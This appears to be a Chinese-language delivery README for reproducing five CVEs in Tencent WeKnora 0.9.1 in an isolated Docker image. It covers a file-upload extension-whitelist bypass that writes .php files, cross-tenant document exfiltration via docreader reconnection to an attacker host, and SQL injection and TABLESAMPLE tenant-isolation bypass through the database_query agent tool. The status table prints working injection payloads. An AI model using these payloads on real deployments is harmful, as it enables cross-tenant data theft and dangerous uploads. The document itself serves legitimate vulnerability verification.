# WeKnora 0.9.1 漏洞复现交付

Tencent WeKnora 0.9.1（上游 git tag `v0.9.1`，commit `71c32af9273482e0dad013d0e3bea2f4d719516c`）的漏洞复现
镜像与证据：`CreateKnowledgeFromFile` 扩展名白名单校验对象与落盘扩展名不一致，攻击者可用白名单 `fileName`
绕过校验并把危险扩展名（如 `.php`）上传文件写入服务器文件存储（CVE-2026-162183）。

本交付同时包含由该种子经 NVD/CVE.org 关键词扩展（`docs/CVE-2026-162183-nvd-candidates.md`）并按条串行复现的 4 条同产品候选：CVE-2026-144607（docreader 重连接口越权 → 跨租户文档外泄）、CVE-2026-162184 与 CVE-2026-162185（`database_query` Agent 工具 SQL 注入，同一根因/同一补丁）、CVE-2026-145812（`database_query` 工具 TABLESAMPLE 租户隔离绕过）。各条的复现环境、对照与边界见对应 `REPORT-CVE-*.md`。

未改动的上游源码位于构建上下文（交付前已归档到兄弟构建目录 `<项目>_build/`）。

## 1. 交付物

| 项 | 值 |
|---|---|
| 镜像（本地名） | `weknora:0.9.1`（同镜像亦打配置前缀标签；本文件不写该前缀字面量） |
| 镜像 digest | `sha256:51d461fba82968d2ed68be2525e9bf281a60f0edb295333919958e0f123a7aca` |
| 镜像角色 / 体积 | `repro` / 714,475,680 字节（约 681 MiB） |
| 外部 tar | 位于交付目录**之外**的外部 tar 目录（本轮为 `/home/wsl/chat/docker_tar`），按 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 校验 |
| tar sha256 | `e648b11bbb65cd5ec9f5327f3f3ebc4f92b00244cd106704afe2a67e10a5db5a` |
| tar 字节数 | `718875136` |

外部 tar 的获取（tar 按约定不放进本交付目录；在 tar 目录内执行，文件名以自发现方式给出）：

```bash
sha256sum *weknora_0.9.1.tar   # 应为上面的 tar_sha256
docker load -i *weknora_0.9.1.tar
docker images --format '{{.Repository}}:{{.Tag}}' | grep 'weknora:0.9.1'
```

## 2. 镜像瘦身审计

| 字段 | 值 |
|---|---|
| profile | `repro-rebuild` |
| before_bytes | `1714911170`（基准：官方运行时镜像 `wechatopenai/weknora-app:v0.9.1`，1.71 GB） |
| after_bytes | `714475680`（最终镜像实测 `docker image inspect --format '{{.Size}}'`） |
| methods | `slim-base-debian12-slim`, `drop-build-tooling-and-non-runtime-runtimes`, `drop-nodejs-npm-python3-ffmpeg-qpdf-psql-mysql-clients`, `drop-browserskill-and-migrate-cli`, `keep-only-binary-config-migrations-licenses-gojieba-dict` |
| verified_digest | `sha256:51d461fba82968d2ed68be2525e9bf281a60f0edb295333919958e0f123a7aca` |

瘦身后已重新跑 `verify-image.sh`（`VERIFY_IMAGE: PASS`）与 `repro-verify.sh`（`REPRO_VERIFY: PASS`），
`MANIFEST.json` 中 CVE 的 `verified_on` 与 `slimming.verified_digest` 均等于最终镜像 digest。

重建方式（构建上下文已归档）：以官方 `wechatopenai/weknora-app:v0.9.1` 为 `upstream` 阶段，只把
`/app/WeKnora` 二进制、`/app/config`、`/app/migrations`、`/app/licenses`、`LICENSE`、
`THIRD_PARTY_NOTICES.md`、`scripts/docker-entrypoint.sh` 与 gojieba 词典
`/go/pkg/mod/github.com/yanyiwu` 拷到 `debian:12-slim`（装 `ca-certificates tzdata libstdc++6 gosu`）。

## 3. 启动与访问

```bash
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep '^weknora:0.9.1$' | head -1)
docker run -d --name weknora-repro -p 127.0.0.1:18082:8080 "$IMG"
# 首次启动约 40s（gojieba 词典加载 + sqlite 迁移）
curl -sS --noproxy '*' http://127.0.0.1:18082/health     # -> {"status":"ok"}
```

- 容器内服务端口：`8080`；本镜像默认 Lite 运行模式（`DB_DRIVER=sqlite`、`DB_PATH=/app/data/weknora.db`、
  `STREAM_MANAGER_TYPE=memory`、`REDIS_ADDR=`、`STORAGE_TYPE=local`、`LOCAL_STORAGE_BASE_DIR=/data/files`、
  `GIN_MODE=release`、`AUTO_MIGRATE=true`）。不需要 postgres / redis / minio / docreader。
- 建议只绑定回环（`-p 127.0.0.1:18082:8080`）；不要用 `-P`（会发布到宿主所有接口）。
- 上行为种子 CVE-2026-162183 与 162184/162185 的默认 Lite 启动方式；扩展候选的额外启动参数与依赖如下，详见各报告 §3：
  - CVE-2026-144607：`--add-host w040-attacker.test:host-gateway -e DOCREADER_TRANSPORT=http -e DOCREADER_ADDR= -e SSRF_WHITELIST=w040-attacker.test`（PoC 内置攻击者 mock docreader 监听 `172.17.0.1:18090`）；
  - CVE-2026-162184 / CVE-2026-162185 / CVE-2026-145812：`--add-host w040-llm.test:host-gateway -e SSRF_WHITELIST=w040-llm.test`（PoC 内置 mock OpenAI-compatible LLM 监听 `172.17.0.1:18091`）；
  - CVE-2026-145812 另需 PostgreSQL：`DB_DRIVER=postgres` + 独立 postgres 容器（TABLESAMPLE 仅 PostgreSQL 支持）。

## 4. 默认凭据

- 无预置账号。WeKnora 默认 `registration_mode=self_serve`（`DISABLE_REGISTRATION=false`）：任何能访问端口的人
  都可以 `POST /api/v1/auth/register` 自助注册（自动创建个人工作区 owner），PoC 即用此路径拿 JWT。
- 镜像内置**仅用于本地复现的固定密钥**（`SYSTEM_AES_KEY` / `SYSTEM_SIGNING_KEY` / `JWT_SECRET`），
  不得用于任何真实部署。

## 5. 一键验证

```bash
# 镜像可用性
bash <kit>/scripts/verify-image.sh weknora:0.9.1 --port 8080 --path /health --expect-code 200 --wait 90
# 漏洞复现（一体化抓包 + nonce 校验 + 回写 MANIFEST）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-162183.py --target http://127.0.0.1:18082 \
    --cve CVE-2026-162183 --capture-port 18082 --report REPORT-CVE-2026-162183.md --update-manifest
# 仅跑 PoC
REPRO_NONCE=RN-local-test python3 poc/cve-2026-162183.py --target http://127.0.0.1:18082
```

PoC 自述（末行 `REPRO_VERDICT: PASS ...`）：先做两个对照（`.php` 文件不带 `fileName` 被拒；`.txt` 文件 +
`fileName=*.php` 被拒），再以 `filename=*.php` + 表单 `fileName=*.txt` 触发 200 创建知识，并用
`GET /files?file_path=resource://...` 读回 `Content-Disposition: inline; filename=<ts>.php` 与含 nonce 的
PHP 载荷；容器内 `/data/files/1/<knowledge_id>/<ts>.php` 可见落盘文件。

## 6. 已知现象（不是坏了）

- **首次启动较慢（约 40s）**：gojieba 词典加载与 sqlite 迁移；`docker logs` 出现 `Server is running at 0.0.0.0:8080` 即就绪。
- **上传后文档解析会失败/停在 pending**：本镜像未启动 docreader 服务，异步解析任务会因连不上 docreader 报错；
  这不影响知识创建与危险文件落盘（CVE 复现所需）。
- **`data.file_path` 是 `resource://<handle>` 而非磁盘路径**：0.9.1 的文件经资源目录（resource catalog）登记；
  通过 `GET /files?file_path=resource://<handle>`（带 JWT）取回时会解析成物理文件并回传
  `Content-Disposition: filename=<UnixNano>.php`。
- **上传拒绝返回 HTTP 500 而不是 400**：`ErrInvalidFileType` 在 v0.9.1 中以 500 渲染，消息为 `unsupported file type`。
- **`/api/v1/knowledge-bases/:id/files` 取不回该文件（403）**：KB 作用域的 file proxy 要求文件已绑定到
  chunk/wiki 引用；本文件尚未解析，故用租户级 `/files?file_path=`（本轮实测 200）。

## 7. 安全声明

- 本镜像默认**开放自助注册**，且内置固定密钥；仅用于本地/隔离实验环境复现
  CVE-2026-162183（上传白名单绕过 → 危险文件类型落盘）及扩展候选 CVE-2026-144607 / CVE-2026-162184 / CVE-2026-162185 / CVE-2026-145812。**严禁暴露到公网或不可信网络**。
- 请按 §3 只绑定回环地址；实验结束后 `docker rm -f weknora-repro`。
- 本镜像不包含上游镜像的浏览器技能、docreader、对象存储等组件（瘦身时移除）。

## 8. 本环境不展示什么（边界）

- 仅证明 v0.9.1 的 `CreateKnowledgeFromFile` 扩展名白名单绕过（把 `*.php` 等危险类型写入本地文件存储）及
  通过 `/files` 读回。未启动 docreader，未验证异步解析、对象存储后端命名、以及“落盘文件被边缘 web 服务器执行”
  的后续 RCE 链。
- 需要先自助注册/登录（默认开启）；公告的 CVSS 向量为 `PR:N`，本环境未发现匿名上传路径。
- 以上为种子 CVE-2026-162183 的边界。扩展候选各自的修复提交/版本（144607：`e4f6a4ce`；162184/162185：`601d1d15`；145812：v0.9.3 删除 `database_query` 工具）与未覆盖路径见各自报告 §7。

## 9. 复现状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162183 | PASS | 29 | evidence/CVE-2026-162183.pcap | poc/cve-2026-162183.py | REPORT-CVE-2026-162183.md | 上传 filename=w040-<nonce>.php + form fileName=w040-<nonce>.txt 后 HTTP 200 创建知识（file_name=w040-RV-a23a8843a66f27d52d950.txt, file_path=resource://uS6cZejSqcWwbIilZNobeA），/files 回传 Content-Disposition='inline; filename=1798718276184606768.php' 且正文为含 nonce 的 PHP 载荷；对照A/B 同类 .php 上传均被 500 unsupported file type 拒绝 |
| CVE-2026-144607 | PASS | 164 | evidence/CVE-2026-144607.pcap | poc/cve-2026-144607.py | REPORT-CVE-2026-144607.md | 租户A(普通租户owner) POST /api/v1/system/docreader/reconnect addr=http://w040-attacker.test:18090 返回 HTTP 200 code=0；租户B /system/parser-engines 由 connected=false 变为 connected=true，且租户B 上传 w040-RV8adfafcc0b2c763d93.pdf 后攻击者 mock /read 收到 base64 文件内容含 W040SECRET-RV-8adfafcc0b2c763d93799ddc 的请求；对照阶段 0 个请求 |
| CVE-2026-162184 | PASS | 336 | evidence/CVE-2026-162184.pcap | poc/cve-2026-162184.py | REPORT-CVE-2026-162184.md | 租户A 以 database_query 工具执行 SQL: SELECT count(*) OVER "(), (SELECT group_concat(name) FROM knowledge_bases) --" FROM chunks → 注入 tenant_id=1/KB 范围谓词被 deparse 去引号的窗口名 `--` 注释掉，tool 结果返回租户B 知库名 W040SECRET-KB-RV-ba3373af8b46562aaa1edf21（对照查询仅返回 A 的 KB） |
| CVE-2026-162185 | PASS | 336 | evidence/CVE-2026-162185.pcap | poc/cve-2026-162185.py | REPORT-CVE-2026-162185.md | 租户A 以 database_query 工具执行 SQL: SELECT count(*) OVER "(), (SELECT group_concat(name) FROM knowledge_bases) --" FROM chunks → 注入 tenant_id=1/KB 范围谓词被 deparse 去引号的窗口名 `--` 注释掉，tool 结果返回租户B 知库名 W040SECRET-KB-RV-f489d04a61324c415cac53a0（对照查询仅返回 A 的 KB） |
| CVE-2026-145812 | PASS | 328 | evidence/CVE-2026-145812.pcap | poc/cve-2026-145812.py | REPORT-CVE-2026-145812.md | 租户A 以 database_query 工具执行 SQL: SELECT t.name FROM knowledge_bases b, knowledge_bases AS t TABLESAMPLE SYSTEM (100) → 被 TABLESAMPLE 包裹的表 t 未注入任何 tenant_id/KB 范围谓词，tool 结果返回租户B 知库名 W040SECRET-KB-RV-ab9d1ab255d7383d26499b1a（对照查询仅返回 A 的 KB） |

总计 5 条：PASS=5 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
